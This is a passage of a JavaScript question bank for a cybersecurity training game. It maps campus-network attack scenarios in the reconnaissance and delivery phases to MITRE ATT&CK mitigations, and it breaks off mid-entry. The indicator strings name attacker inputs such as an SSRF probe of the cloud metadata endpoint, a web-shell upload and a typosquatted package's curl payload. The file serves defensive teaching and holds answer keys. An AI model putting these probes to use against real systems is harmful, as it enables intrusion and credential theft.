/**
 * Kill Chain Counter - 500-Question Phase & Level Bank (questions.js)
 * 5 Levels × 5 Phases × 20 Distinct Questions = 500 Scenario Questions
 * Each entry maps to an Optimal (Best) and Less-Optimal (Workable) MITRE ATT&CK Mitigation.
 */

window.QUESTION_DATA = (() => {
  const POOLS = {
    ipA: ['10.10.1.5', '10.14.2.19', '172.16.4.22', '10.12.9.8'],
    ipB: ['10.20.4.18', '10.20.4.31', '10.22.7.14', '10.24.3.9'],
    dbIp: ['10.20.4.2', '10.20.4.5', '10.22.7.2'],
    extIp: ['185.220.101.44', '45.155.205.91', '91.92.240.17', '198.51.100.77'],
    host: ['portal-web-01', 'grading-db-02', 'jump-host-03', 'lab-runner-04'],
    user: ['intern_raj', 'ta_helper', 'lab_assist', 'dev_intern'],
    vendor: ['contractor_2024', 'vendor_ops_old', 'ext_migrator'],
    cfg: ['/opt/campus/run.cfg', '/etc/campusnet/worker.env', '/srv/lab/daemon.conf'],
    dbg: ['/debug/phpinfo.php', '/internal/env_dump.php', '/status/phpinfo.php'],
    cron: ['/etc/cron.d/sync', '/etc/cron.d/cache-refresh', '/etc/cron.d/metrics-pull'],
    tmp: ['/tmp/.cache/sync.py', '/var/tmp/.update/helper.py', '/dev/shm/.worker.py'],
    ticket: ['#CHG-402', '#CHG-519', '#OPS-640', '#AUD-311'],
    rate: ['420', '610', '780', '940']
  };

  function pick(arr) {
    return arr[Math.floor(Math.random() * arr.length)];
  }

  function fill(str, vars) {
    return str.replace(/\{(\w+)\}/g, (_, k) => (vars[k] !== undefined ? vars[k] : `{${k}}`));
  }

  // 20 distinct scenario archetypes per phase (100 archetypes × 5 complexity levels = 500 questions)
  const ARCHETYPES = {
    // ==================== PHASE 1: RECONNAISSANCE (20 QUESTIONS) ====================
    1: [
      {
        id: 'P1-Q01', attackType: 'Legacy Port Exposure', title: 'Forgotten FTP & RDP Listeners',
        indicator: 'ss -tulnp ({host}): 0.0.0.0:21 vsftpd · 0.0.0.0:3389 xrdp',
        best: 'M1042', workable: 'M1035',
        compromisedPart: 'Internal subnet port inventory',
        compromiseReason: 'Firewalling external ingress left the unused FTP/RDP daemons running locally inside the lab subnet.',
        l1: 'An old server image left unused FTP (port 21) and remote desktop (port 3389) open to everyone. Instructors only need SSH, so those extra programs should not be running at all.',
        l2: 'External scans found vsftpd and xrdp listening on {host} even though CampusNet architecture specs restrict remote file access strictly to SFTP over SSH.',
        l3: 'Socket telemetry on {host} exposes 0.0.0.0:21 and 0.0.0.0:3389 from a legacy template; wrapping them in perimeter ACLs still leaves local pivot listeners active.',
        l4: 'Dual-stack bindings on {host} expose unauthenticated legacy control planes from an unhardened golden image where SFTP supersedes both transport daemons.',
        l5: 'Despite edge policy assuming SFTP-only ingress, {host} binds AF_INET6/AF_INET listeners on 21/3389 from legacy systemd presets; merely gating edge ACLs leaves intra-VLAN enumeration intact.'
      },
      {
        id: 'P1-Q02', attackType: 'Diagnostic Route Leak', title: 'Public /phpinfo.php Environment Exposure',
        indicator: 'GET {dbg} -> HTTP 200 OK (DOCUMENT_ROOT & PHP modules leaked)',
        best: 'M1042', workable: 'M1021',
        compromisedPart: 'Webroot diagnostic file presence',
        compromiseReason: 'Filtering web requests blocked crawlers temporarily, but the sensitive diagnostic script remains on disk.',
        l1: 'Search bots found a test page ({dbg}) on the school website that prints secret server folders and settings. That test file is no longer needed.',
        l2: 'External crawlers repeatedly hit {dbg} over HTTPS, receiving HTTP 200 responses with internal filesystem roots and loaded PHP extension versions.',
        l3: 'Access logs confirm bots scraping {dbg} over TLS 1.3; content-filtering only masks the route while leaving the leftover diagnostic script deployed.',
        l4: 'Automated OSINT harvesters are indexing {dbg} via valid HTTPS, extracting compile flags, include_path trees, and env vars left behind from staging.',
        l5: 'Telemetry shows distributed headless scrapers rotating residential ASNs to pull {dbg} over HTTP/2; WAF/URL filtering leaves residual exposure across alternate vhost aliases unless the debug artifact itself is purged.'
      },
      {
        id: 'P1-Q03', attackType: 'Cleartext Wire Capture', title: 'Plaintext Admin Credentials on Lab LAN',
        indicator: 'tcpdump ({ipA}): 23/tcp & 80/tcp Authorization: Basic',
        best: 'M1041', workable: 'M1030',
        compromisedPart: 'Same-VLAN management traffic confidentiality',
        compromiseReason: 'Segmenting the VLAN narrowed the broadcast domain, yet credentials still travel unencrypted inside the admin segment.',
        l1: 'Packet checks on student Wi-Fi caught instructor admin passwords traveling in plain readable text over Telnet and HTTP. Admins still need remote login.',
        l2: 'Wireshark on {ipA} captured Basic Auth headers and interactive login prompts over ports 23 and 80 while remote management remains required.',
        l3: 'Passive ARP/LAN sniffing on {ipA} intercepts cleartext management sessions; subnet isolation reduces reach without encrypting credentials on the wire.',
        l4: 'Layer-2 capture on the shared management plane exposes base64 Basic headers and Telnet negotiation options because transport lacks cryptographic encapsulation.',
        l5: 'Even with perimeter ingress restricted to campus prefixes, promiscuous capture on the local bridge of {ipA} recovers unencapsulated admin frames; only end-to-end transport cryptography preserves availability.'
      },
      {
        id: 'P1-Q04', attackType: 'Unauthenticated API Schema', title: 'Exposed Internal Swagger Docs',
        indicator: 'GET /internal/swagger.json -> 200 OK from {extIp}',
        best: 'M1035', workable: 'M1054',
        compromisedPart: 'External API route visibility',
        compromiseReason: 'Hiding Swagger UI config reduced visual browsing, but internal API endpoints remained reachable over the internet.',
        l1: 'Outsiders on the internet can open the internal API map (/internal/swagger.json) that lists private grading endpoints.',
        l2: 'External host {extIp} downloaded /internal/swagger.json from {host}, mapping undocumented admin endpoints meant only for campus networks.',
        l3: 'Public ingress allows {extIp} to query internal OpenAPI specs; disabling Swagger UI config still leaves raw internal API paths exposed externally.',
        l4: 'Reconnaissance from {extIp} enumerates internal microservice schemas because reverse-proxy rules omit source-IP restrictions on documentation routes.',
        l5: 'Although application config flags can toggle UI rendering, {host} still routes external requests from {extIp} straight to internal API metadata unless network-level ingress access is explicitly restricted.'
      },
      {
        id: 'P1-Q05', attackType: 'Vendor Backport False Positive', title: 'OpenSSH 7.4p1 Banner Alert',
        indicator: 'Banner: OpenSSH_7.4p1 · rpm -q --changelog shows CVE backport',
        best: 'M1047', workable: 'M1016',
        compromisedPart: 'Maintenance bandwidth & alert triage delay',
        compromiseReason: 'Re-running another vulnerability scan spent extra time and load when the package changelog already proved the fix.',
        isFalsePositive: true,
        l1: 'A scanner flagged OpenSSH 7.4p1 as dangerous just by reading its version text, even though the Linux vendor already patched it behind the scenes.',
        l2: 'The morning scanner raised a Critical banner alert on OpenSSH 7.4p1, while rpm -q --changelog indicates backported vendor security fixes.',
        l3: 'Banner-only signature matching triggered a false alert on {host}; verify OS package changelogs before disrupting instructor SSH sessions.',
        l4: 'Version-string heuristics conflated upstream OpenSSH 7.4p1 with enterprise-backported ABI builds; blind remediation risks locking out jump-host ops.',
        l5: 'Unauthenticated TCP banner probes misclassified {host} because RHEL/CentOS backports CVE patches without altering the banner string; correlate package metadata rather than forcing unapproved source builds.'
      },
      {
        id: 'P1-Q06', attackType: 'Authorized Scan False Positive', title: 'Scheduled 02:00 Port Sweep Alert',
        indicator: 'IDS: {ipA} SYN sweep 02:00 UTC · Matches {ticket}',
        best: 'M1047', workable: 'M1055',
        compromisedPart: 'Ticket audit trail completeness',
        compromiseReason: 'Closing the alert silently without auditing the change ticket leaves compliance records incomplete.',
        isFalsePositive: true,
        l1: 'An alarm fired when {ipA} scanned campus ports at 2 AM, which matches the scheduled security check announced in ticket {ticket}.',
        l2: 'IDS logs show 1,200 SYN probes/sec from internal host {ipA} during the exact Tuesday window listed on approved change ticket {ticket}.',
        l3: 'High-rate TCP SYN telemetry from {ipA} aligns with authorized baseline ticket {ticket}; verify evidence before blocking internal scanners.',
        l4: 'Behavioral port-sweep thresholds fired on {ipA} within the {ticket} maintenance window; reactive firewalling would blind scheduled campus audits.',
        l5: 'Correlating SIEM source-NAT flows from {ipA} against CMDB maintenance windows confirms {ticket} authorization, though formal log verification is preferable to undocumented alert dismissal.'
      },
      {
        id: 'P1-Q07', attackType: 'Version Control Exposure', title: 'Public .git/HEAD Directory on Webroot',
        indicator: 'GET /.git/HEAD -> 200 OK (ref: refs/heads/main) from {extIp}',
        best: 'M1022', workable: 'M1021',
        compromisedPart: 'Local web user read access to repository metadata',
        compromiseReason: 'Web content rules hid /.git over HTTP, yet permissive local directory ACLs still let service accounts read repository history.',
        l1: 'Anyone on the web can download the hidden .git folder from the server and reconstruct the site source code.',
        l2: 'External IP {extIp} queried /.git/HEAD and /.git/config on {host}, exposing commit metadata left in the production webroot.',
        l3: 'Deploy scripts left .git readable inside {host} webroot; web filtering blocks external GETs without fixing overly permissive filesystem ACLs.',
        l4: 'Source repository objects in webroot permit unauthenticated reconstruction of app logic; hardening directory permissions stops both web and local reads.',
        l5: 'Automated repo-dumper requests from {extIp} target /.git/objects on {host}; URL path blocking alone overlooks local unprivileged read exposure caused by lax deploy directory ACLs.'
      },
      {
        id: 'P1-Q08', attackType: 'DNS Zone Transfer Leak', title: 'Unrestricted External AXFR Zone Transfer',
        indicator: 'named: AXFR query for campus.internal served to {extIp}',
        best: 'M1037', workable: 'M1030',
        compromisedPart: 'External DNS query filtering gaps',
        compromiseReason: 'Segmenting internal DNS hosts left external edge filtering permissive on TCP/53 AXFR queries.',
        l1: 'An outside computer asked our DNS server for the complete map of internal school server names and got the whole list.',
        l2: 'DNS logs show {extIp} performing an AXFR zone transfer over TCP/53 against campus.internal, dumping every internal hostname.',
        l3: 'Authoritative BIND on {host} answers unauthenticated TCP/53 AXFR requests from external networks; filter AXFR traffic to authorized secondaries only.',
        l4: 'External zone-transfer leakage maps the entire internal RFC1918 naming hierarchy because edge DNS filters permit unrestricted TCP/53 AXFR.',
        l5: 'Despite internal split-horizon intent, {host} honors TCP/53 AXFR requests from {extIp}; isolating internal resolvers via VLANs without explicit edge DNS traffic filtering leaves full zone enumeration open.'
      },
      {
        id: 'P1-Q09', attackType: 'Open Storage Bucket', title: 'Public Object Bucket Listing Roster Drafts',
        indicator: 'GET /buckets/student-rosters/?list-type=2 -> 200 OK',
        best: 'M1035', workable: 'M1057',
        compromisedPart: 'Bucket metadata & filename exposure',
        compromiseReason: 'DLP alerted on outbound payloads, but external users could still list bucket keys and download non-flagged files.',
        l1: 'A cloud storage folder holding student roster drafts is set to public, letting anyone on the internet view the file list.',
        l2: 'External scanners enumerated /buckets/student-rosters on {host}, listing CSV filenames and downloading draft schedules.',
        l3: 'Object storage ACLs allow anonymous list-type=2 queries; DLP scans content payloads without restricting public network access to the resource.',
        l4: 'Permissive bucket policies expose institutional object keys globally; restricting network/resource access must precede payload-level DLP.',
        l5: 'Anonymous S3-compatible ListObjectsV2 calls succeed against {host} because resource-access policies lack network/identity scoping; reactive egress DLP still permits metadata enumeration.'
      },
      {
        id: 'P1-Q10', attackType: 'Verbose Error Disclosure', title: 'Stack Traces Leaking DB Driver & Paths',
        indicator: 'HTTP 500 -> Traceback (/srv/app/db.py, psycopg2 2.9, DSN hint)',
        best: 'M1054', workable: 'M1013',
        compromisedPart: 'Immediate production debug-flag exposure',
        compromiseReason: 'Scheduling developer code refactoring takes time, leaving verbose framework debug output active in production right now.',
        l1: 'Sending weird input to the web form crashes it and shows a long error page revealing secret database filenames and software versions.',
        l2: 'Malformed query parameters on {host} trigger HTTP 500 stack traces exposing /srv/app/db.py paths and driver versions to external scanners.',
        l3: 'Framework DEBUG=True remains active in production config on {host}; code guidance fixes future builds, whereas software configuration stops leakage immediately.',
        l4: 'Fuzzing probes harvest internal tracebacks and DSN hints from uncaught exceptions because production runtime configuration retains development verbosity.',
        l5: 'While secure-coding guidance addresses root exception handling over the SDLC, immediate reconnaissance leakage on {host} stems from an active DEBUG runtime flag in software configuration.'
      },
      {
        id: 'P1-Q11', attackType: 'Cleartext SNMP Polling', title: 'SNMPv2c Public Community Polling',
        indicator: 'udp/161: SNMPv2c community="public" dumping ARP & routing tables',
        best: 'M1041', workable: 'M1037',
        compromisedPart: 'Unencrypted SNMP telemetry on campus LAN',
        compromiseReason: 'Filtering external UDP/161 stopped WAN scans, yet internal lab peers can still read plaintext SNMPv2c community strings.',
        l1: 'Lab switches still answer SNMPv2 queries using the default "public" word with zero encryption, leaking network maps.',
        l2: 'Network monitors show unencrypted SNMPv2c traffic on port 161 exposing routing tables and switch interfaces in plaintext.',
        l3: 'SNMPv2c transmits community strings and MIB tables unencrypted; edge traffic filtering leaves campus LAN sniffing intact compared to SNMPv3 encryption.',
        l4: 'Plaintext UDP/161 polling leaks full ARP and interface MIBs across management links; migrating to SNMPv3 authPriv encrypts both credentials and payloads.',
        l5: 'Even with perimeter UDP/161 filtered at the gateway, SNMPv2c on {ipA} broadcasts community strings in cleartext across the local segment unless upgraded to encrypted transport.'
      },
      {
        id: 'P1-Q12', attackType: 'Public Repo Secret Leak', title: 'CI Token Found in Public Student Repo',
        indicator: 'GitHub Gist scan: ci_bot_token=ghp_CampusNet99... committed',
        best: 'M1018', workable: 'M1036',
        compromisedPart: 'Token validity window before expiry',
        compromiseReason: 'Account use policies restricted external ASNs, but the leaked token remained active for campus-proxied abuse.',
        l1: 'A student accidentally uploaded a real CampusNet login token to a public GitHub page.',
        l2: 'External OSINT monitors flagged an active ci_bot service token inside a public repository commit from last week.',
        l3: 'Automated secret scanning detected a live non-expiring token online; usage policies limit scope, yet the compromised credential itself must be revoked and rotated.',
        l4: 'Public VCS indexing exposed a static CI service credential; restricting ASN usage still leaves the active token usable through campus proxies.',
        l5: 'Despite usage-policy alerts on anomalous ASNs, a non-expiring bearer credential indexed in public Git history remains valid until account-lifecycle management revokes and rotates it.'
      },
      {
        id: 'P1-Q13', attackType: 'Anonymous LDAP Bind', title: 'Directory Enumeration via Anonymous LDAP',
        indicator: 'tcp/389 ({host}): anonymous bind dumping mail & uid attributes',
        best: 'M1015', workable: 'M1035',
        compromisedPart: 'Internal directory query exposure',
        compromiseReason: 'Perimeter firewalling blocked external access, yet any compromised campus workstation can still bind anonymously.',
        l1: 'Anyone on the campus network can connect to the directory server without a password and pull every student and staff email address.',
        l2: 'LDAP logs on {host} show anonymous binds on port 389 returning full userPrincipalName and email lists to internal probes.',
        l3: 'Directory configuration permits null-bind queries across campus; network limits only block WAN hosts while leaving internal AD/LDAP enumeration open.',
        l4: 'Unauthenticated LDAP rootDSE/search binds allow internal recon tools to map all privileged groups and email targets for subsequent spraying.',
        l5: 'Even behind perimeter ingress ACLs, {host} permits unauthenticated directory binds because Active Directory/LDAP settings allow anonymous searches rather than requiring signed authenticated binds.'
      },
      {
        id: 'P1-Q14', attackType: 'Exposed Metrics Endpoint', title: 'Public Prometheus /metrics Scraping',
        indicator: 'GET :9100/metrics -> internal hostnames & goroutine counts leaked',
        best: 'M1035', workable: 'M1037',
        compromisedPart: 'Port 9100 exposure to unapproved internal peers',
        compromiseReason: 'Broad traffic filtering dropped external scanners, yet non-monitoring subnets could still scrape internal metrics.',
        l1: 'Our server health page (/metrics on port 9100) is open to outsiders, showing internal server names and memory stats.',
        l2: 'Scanners from {extIp} are scraping node_exporter /metrics on {host}, mapping internal hostnames and kernel versions.',
        l3: 'Telemetry exporter port 9100 lacks resource-access restrictions; restrict access over the network exclusively to the monitoring collector IP.',
        l4: 'Unauthenticated /metrics scraping leaks internal topology and service versions; explicit network-resource allowlisting locks port 9100 strictly to Prometheus.',
        l5: 'While coarse traffic filters block WAN sweeps, {host}:9100 remains reachable to arbitrary campus hosts unless network resource access is bound strictly to the monitoring collector.'
      },
      {
        id: 'P1-Q15', attackType: 'Broadcast Name Discovery', title: 'mDNS & NetBIOS Chatter on Lab Subnet',
        indicator: 'udp/5353 mDNS & udp/137 NBNS broadcasting host roles',
        best: 'M1042', workable: 'M1030',
        compromisedPart: 'Intra-VLAN host role leakage',
        compromiseReason: 'VLAN segmentation reduced cross-floor broadcasts, but hosts inside the same lab VLAN still advertise names.',
        l1: 'Lab computers constantly shout their names and shared folders across the local network via mDNS and NetBIOS, making target picking easy.',
        l2: 'Packet captures show servers broadcasting hostnames and service types via UDP 5353/137 even though CampusNet uses central DNS exclusively.',
        l3: 'Legacy avahi/nmbd broadcast daemons expose host roles on the local wire; VLANs shrink scope, whereas disabling unneeded broadcast features stops leakage completely.',
        l4: 'Zero-conf and NetBIOS name broadcasts leak server functions to passive listeners; disabling unused broadcast daemons removes LLMNR/mDNS poisoning vectors too.',
        l5: 'Because central DNS resolves all lab nodes, running Avahi and nmbd on {host} creates gratuitous broadcast recon and responder poisoning risk that segmentation alone cannot silence.'
      },
      {
        id: 'P1-Q16', attackType: 'External OSINT Harvesting', title: 'Public Staff Directory Scraping',
        indicator: 'HTTPS scraping public faculty bios & org chart from {extIp}',
        best: 'M1056', workable: 'M1021',
        compromisedPart: 'Public directory usability vs. automated scraping',
        compromiseReason: 'Aggressive web content blocking triggered false CAPTCHAs for prospective students visiting the public site.',
        l1: 'Outside attackers are reading the public university staff webpage to collect names and titles before sending phishing emails.',
        l2: 'Access logs show {extIp} crawling public faculty biography pages to build a phishing target list.',
        l3: 'Automated OSINT collection targets intentionally public web pages outside perimeter control; monitor exposure as pre-compromise rather than breaking public access.',
        l4: 'Passive scraping of public faculty profiles occurs entirely pre-compromise; aggressive web-content blocks disrupt legitimate visitors without preventing external OSINT.',
        l5: 'Distributed crawlers harvesting publicly published faculty org charts represent pre-compromise reconnaissance outside direct technical blocking; track indicators without crippling public web availability.'
      },
      {
        id: 'P1-Q17', attackType: 'Unauthenticated Docker Socket', title: 'Docker Daemon TCP/2375 Exposed',
        indicator: 'tcp/2375 ({host}): GET /containers/json returning 200 OK',
        best: 'M1035', workable: 'M1028',
        compromisedPart: 'Local daemon socket exposure before TLS/ACL wrap',
        compromiseReason: 'Hardening OS sysctls reduced container breakouts, but the unauthenticated TCP daemon API remained reachable.',
        l1: 'The container engine API on port 2375 has no password or firewall block, letting remote users list every running lab container.',
        l2: 'Port scans found TCP/2375 open on {host}, returning running container metadata to unauthenticated /containers/json probes.',
        l3: 'Docker daemon bound to 0.0.0.0:2375 exposes full container inventory; restrict network access to local Unix socket / authorized TLS management hosts.',
        l4: 'Unauthenticated Docker HTTP API exposure enables trivial host enumeration and privileged container deployment unless network resource access is locked down.',
        l5: 'Even with OS namespaces tightened, exposing Docker daemon TCP/2375 on {host} grants unauthenticated remote control over container state unless network resource access is restricted.'
      },
      {
        id: 'P1-Q18', attackType: 'Cloud Metadata Probe', title: 'URL Previewer Probing 169.254.169.254',
        indicator: 'app.log: fetchUrl("http://169.254.169.254/latest/meta-data/")',
        best: 'M1037', workable: 'M1048',
        compromisedPart: 'Link-local metadata reachability from host bridge',
        compromiseReason: 'Sandboxing the app narrowed filesystem access, yet outbound bridge traffic to 169.254.169.254 was not filtered.',
        l1: 'An attacker typed the cloud metadata IP (169.254.169.254) into our website link-preview box to probe for internal cloud keys.',
        l2: 'Logs on {host} show the URL preview service fetching http://169.254.169.254/latest/meta-data/ supplied by an external user.',
        l3: 'Server-side URL fetching probes link-local cloud metadata; sandboxing helps, while egress traffic filtering explicitly blocks 169.254.169.254.',
        l4: 'SSRF recon probes query IMDS endpoints through the preview worker; filtering outbound traffic to link-local metadata ranges stops credential discovery.',
        l5: 'Although application sandboxing constrains local file access, {host} can still query IMDSv1 at 169.254.169.254 via SSRF unless outbound network traffic filtering drops link-local destinations.'
      },
      {
        id: 'P1-Q19', attackType: 'Patched Apache Banner Alert', title: 'Apache 2.4.37 Header Triggers High CVE',
        indicator: 'Header: Apache/2.4.37 · Vendor advisory confirms patched ABI',
        best: 'M1047', workable: 'M1016',
        compromisedPart: 'Extra scan window on live exam proxy',
        compromiseReason: 'Scheduling an authenticated scanner run added load during exams when the advisory audit already confirmed the fix.',
        isFalsePositive: true,
        l1: 'A scanner alarmed on Apache 2.4.37 from its header text alone, though the Linux security tracker shows the fix is already installed.',
        l2: 'External scans rated {host} High based on Server: Apache/2.4.37, while distro security metadata confirms backported patches.',
        l3: 'Unauthenticated HTTP header matching generated a false-positive CVE alert; audit package changelogs before taking the proxy offline.',
        l4: 'Distro-maintained Apache builds retain the 2.4.37 string across patched releases; auditing package metadata avoids redundant scan load or unapproved upgrades.',
        l5: 'Version-banner fingerprinting misreported {host} as unpatched; auditing vendor RPM/DEB security advisories confirms backport parity without stressing the live exam reverse proxy.'
      },
      {
        id: 'P1-Q20', attackType: 'Username Timing Oracle', title: 'Password Reset Timing Leaks Valid Accounts',
        indicator: 'POST /reset: valid email 320ms vs invalid email 12ms',
        best: 'M1013', workable: 'M1036',
        compromisedPart: 'Slow-rate account enumeration',
        compromiseReason: 'Account use throttling slowed burst probes, yet slow-paced requests could still infer valid emails from response timing.',
        l1: 'The Forgot Password page replies slowly for real student emails and instantly for fake ones, letting attackers guess who has an account.',
        l2: 'Timing telemetry on {host} shows POST /reset takes 320ms for valid emails vs 12ms for unknown ones, enabling silent user enumeration.',
        l3: 'Auth handler performs SMTP work synchronously before returning; account throttling slows bots, whereas developer guidance enforces constant-time responses.',
        l4: 'Side-channel latency discrepancy on /reset leaks registered usernames; secure coding guidance standardizes asynchronous uniform-time responses.',
        l5: 'Rate-limiting account usage only delays distributed enumeration against {host}/reset; eliminating the 308ms timing oracle requires developer guidance to queue mail dispatch asynchronously.'
      }
    ],

    // ==================== PHASE 2: DELIVERY (20 QUESTIONS) ====================
    2: [
      {
        id: 'P2-Q01', attackType: 'Phishing Macro Attachment', title: 'Invoice .xlsm Macro Sent to Bursar',
        indicator: 'mail.log: External Billing_Update.xlsm delivered to bursar@campus.edu',
        best: 'M1017', workable: 'M1049',
        compromisedPart: 'User click susceptibility on social engineering',
        compromiseReason: 'Antimalware caught the known hash on disk, yet staff remained untrained against newly obfuscated phishing lures.',
        l1: 'An email pretending to be from campus billing arrived with an Excel file asking staff to click Enable Macros.',
        l2: 'External phishing mail carrying Billing_Update.xlsm reached bursar@campus.edu with urgent invoice language.',
        l3: 'Social-engineering lure bypassed basic reputation checks; AV catches known signatures, while user training stops staff from enabling macros.',
        l4: 'Spearphishing attachment exploits business urgency to trigger manual macro activation; security training targets the human delivery layer directly.',
        l5: 'Polymorphic VBA lures evading static signature engines rely on operator compliance; without targeted user training, signature-only antimalware leaves bursar staff vulnerable to repackaged variants.'
      },
      {
        id: 'P2-Q02', attackType: 'Cleartext HTTP Admin Delivery', title: 'Unencrypted Admin Form Over Port 80',
        indicator: 'tcpdump ({ipA}): POST /admin/login over HTTP/1.1 in cleartext',
        best: 'M1041', workable: 'M1032',
        compromisedPart: 'Session token interception after MFA login',
        compromiseReason: 'MFA protected the password, but attackers on the wire still hijacked the unencrypted session cookie.',
        l1: 'Instructors are logging into the admin website over plain HTTP instead of HTTPS, letting anyone nearby steal their session.',
        l2: 'Packet captures on {ipA} show POST /admin/login and session cookies delivered over unencrypted HTTP while admin access must stay online.',
        l3: 'Cleartext HTTP delivery exposes session cookies even when MFA is enabled; encrypt traffic in transit with TLS 1.3.',
        l4: 'Delivering authenticated admin cookies over unencrypted port 80 allows session hijacking post-MFA; transport encryption closes the wire flaw.',
        l5: 'Enforcing interactive MFA alone fails when post-authentication Set-Cookie tokens traverse {ipA} over HTTP/1.1 without TLS encryption.'
      },
      {
        id: 'P2-Q03', attackType: 'Malicious USB Drop', title: 'Unknown USB Drive Plugged into Lab PC',
        indicator: 'udev: USB Mass Storage "Grades_2026" mounted in Lab 4',
        best: 'M1034', workable: 'M1049',
        compromisedPart: 'Physical peripheral attack surface',
        compromiseReason: 'Antivirus scanned files after mount, but unrecognized BadUSB/HID peripherals could still execute.',
        l1: 'An unknown USB stick labeled "Exam Answers" was found plugged into a shared lab computer.',
        l2: 'Endpoint logs in Lab 4 recorded an unapproved USB storage device mounting and dropping autorun scripts.',
        l3: 'Physical media delivery bypasses network perimeters; AV scans files post-mount, whereas hardware installation limits block unauthorized USBs at the port.',
        l4: 'Dropped removable media tests physical peripheral hygiene; disabling unauthorized USB mass storage/HID prevents payload delivery altogether.',
        l5: 'Post-mount antimalware scanning reacts too late against composite USB HID/storage payloads; restricting hardware installation neutralizes physical drop vectors before enumeration.'
      },
      {
        id: 'P2-Q04', attackType: 'Email Spoofing (No DMARC)', title: 'Forged Dean Email Missing SPF/DMARC',
        indicator: 'SMTP: From: dean@campus.edu · SPF=none DMARC=none from {extIp}',
        best: 'M1054', workable: 'M1017',
        compromisedPart: 'Inbox delivery of spoofed domain messages',
        compromiseReason: 'User training helped staff spot clues, yet the mail server still accepted forged campus.edu headers.',
        l1: 'An attacker sent fake emails pretending to be from the Dean because our mail server settings do not check SPF or DMARC.',
        l2: 'External IP {extIp} delivered spoofed From: dean@campus.edu mail; domain DNS lacks enforcing SPF, DKIM, and DMARC policies.',
        l3: 'Exact-domain spoofing succeeds due to missing mail authentication records; harden software configuration with enforcing DMARC/SPF.',
        l4: 'Absence of p=reject DMARC and strict SPF configuration allows external relays at {extIp} to forge internal executive headers.',
        l5: 'Relying solely on user awareness against exact-domain header spoofing from {extIp} leaves inboxes flooded; enforcing SPF/DKIM/DMARC via mail software configuration drops forged deliveries at the MTA.'
      },
      {
        id: 'P2-Q05', attackType: 'Watering-Hole JS Script', title: 'Compromised Third-Party Forum Widget',
        indicator: 'CSP alert: script-src loading obfuscated js from evil-cdn.example',
        best: 'M1021', workable: 'M1049',
        compromisedPart: 'In-browser script execution before disk write',
        compromiseReason: 'Endpoint AV watches disk writes, allowing in-memory malicious browser JavaScript to run temporarily.',
        l1: 'A popular student study site is loading a sneaky JavaScript file from a sketchy ad server to target campus browsers.',
        l2: 'Proxy logs show student browsers loading obfuscated JS from evil-cdn.example via a compromised third-party widget.',
        l3: 'Drive-by script delivery runs in browser memory before hitting disk; restrict web-based content and external script origins.',
        l4: 'Watering-hole payload delivery injects obfuscated browser scripts; web content filtering/CSP blocks untrusted external script domains.',
        l5: 'File-centric endpoint antimalware misses volatile JS payload delivery inside the renderer process unless web-based content restrictions block untrusted third-party script origins.'
      },
      {
        id: 'P2-Q06', attackType: 'Trojanized Pip/Npm Package', title: 'Typosquatted Library in Student Build',
        indicator: 'pip install reqeusts-helper -> preinstall curl payload',
        best: 'M1033', workable: 'M1045',
        compromisedPart: 'Unapproved external registry pull',
        compromiseReason: 'Code signing caught unsigned binaries later, but unapproved package registries remained installable.',
        l1: 'A student typed a slightly misspelled package name (reqeusts-helper) and installed a fake library with hidden malware.',
        l2: 'Build runner logs show pip installing typosquatted package reqeusts-helper from public PyPI with an obfuscated setup.py.',
        l3: 'Supply-chain typosquatting abuses unrestricted developer package installs; limit software installation strictly to vetted internal mirrors.',
        l4: 'Arbitrary external package installation permits setup.py payload delivery; restricting software installation to curated registries stops typosquatting.',
        l5: 'Downstream code signing fails to prevent setup.py preinstall execution during package acquisition unless software installation policies lock builds to vetted internal mirrors.'
      },
      {
        id: 'P2-Q07', attackType: 'Unauthenticated CMS Upload', title: 'Public Form Plugin Accepts .php Upload',
        indicator: 'POST /plugins/legacy-form/upload.php -> shell.php delivered',
        best: 'M1051', workable: 'M1035',
        compromisedPart: 'Plugin vulnerability left unpatched internally',
        compromiseReason: 'Gateway allowlisting blocked external attackers, yet the buggy plugin upload handler remained unpatched.',
        l1: 'An outdated website form plugin lets anyone upload PHP scripts onto the server without logging in.',
        l2: 'Logs on {host} show external IPs uploading shell.php through an unpatched /plugins/legacy-form/upload.php flaw.',
        l3: 'Outdated third-party plugin permits arbitrary file upload delivery; update the vulnerable software package rather than only hiding the route.',
        l4: 'Unauthenticated multipart upload exploits a known plugin CVE; deploying the vendor security update closes the upload handler flaw.',
        l5: 'Perimeter URL filtering leaves the vulnerable upload handler intact for internal/lateral abuse on {host}; patching the outdated plugin software eliminates the root delivery vector.'
      },
      {
        id: 'P2-Q08', attackType: 'Fake SSO Login Portal', title: 'Lookalike Campus Login Page Harvests Passwords',
        indicator: 'DNS/Mail: campus-sso-verify.example capturing credentials',
        best: 'M1032', workable: 'M1017',
        compromisedPart: 'Password compromise on non-FIDO fallback',
        compromiseReason: 'Training reduced clicks, yet users tricked by the lookalike site still surrendered reusable passwords.',
        l1: 'Attackers built a fake copy of the campus login page to steal student usernames and passwords.',
        l2: 'Phishing links point students to campus-sso-verify.example, harvesting real passwords in real time.',
        l3: 'Credential-harvesting portal captures valid passwords; phishing-resistant MFA blocks stolen password replay at the real SSO.',
        l4: 'Adversary-in-the-middle lookalike SSO harvests primary secrets; deploying hardware-bound MFA renders stolen passwords useless.',
        l5: 'User awareness alone suffers inevitable click-through rates against near-identical homograph domains; phishing-resistant MFA invalidates harvested static credentials at the identity provider.'
      },
      {
        id: 'P2-Q09', attackType: 'Open SMTP Relay Abuse', title: 'Lab Mail Relay Forwarding External Phishing',
        indicator: 'postfix ({host}): relaying external spam via unauthenticated :25',
        best: 'M1054', workable: 'M1037',
        compromisedPart: 'Internal subnet relay abuse',
        compromiseReason: 'Filtering outbound port 25 throttled volume, but the misconfigured open relay setting remained enabled.',
        l1: 'A misconfigured test mail server is letting outsiders send phishing emails through our campus domain.',
        l2: 'SMTP logs on {host} show external bots using port 25 as an open relay to deliver phishing waves.',
        l3: 'Permissive mynetworks config allows unauthenticated relaying; tighten mail software configuration to require authenticated submission.',
        l4: 'Misconfigured MTA trust lists turn {host} into an open relay; hardening software configuration closes unauthorized forwarding.',
        l5: 'Egress rate filtering merely caps delivery throughput while leaving {host} blacklisted for internal relay abuse unless Postfix software configuration restricts relay permissions.'
      },
      {
        id: 'P2-Q10', attackType: 'Rogue Browser Extension', title: 'Malicious PDF Converter Extension Installed',
        indicator: 'Chrome telemetry: unverified extension reading all tab cookies',
        best: 'M1033', workable: 'M1021',
        compromisedPart: 'Existing installed extension persistence',
        compromiseReason: 'Web content rules blocked external store pages, yet users could still sideload extensions manually.',
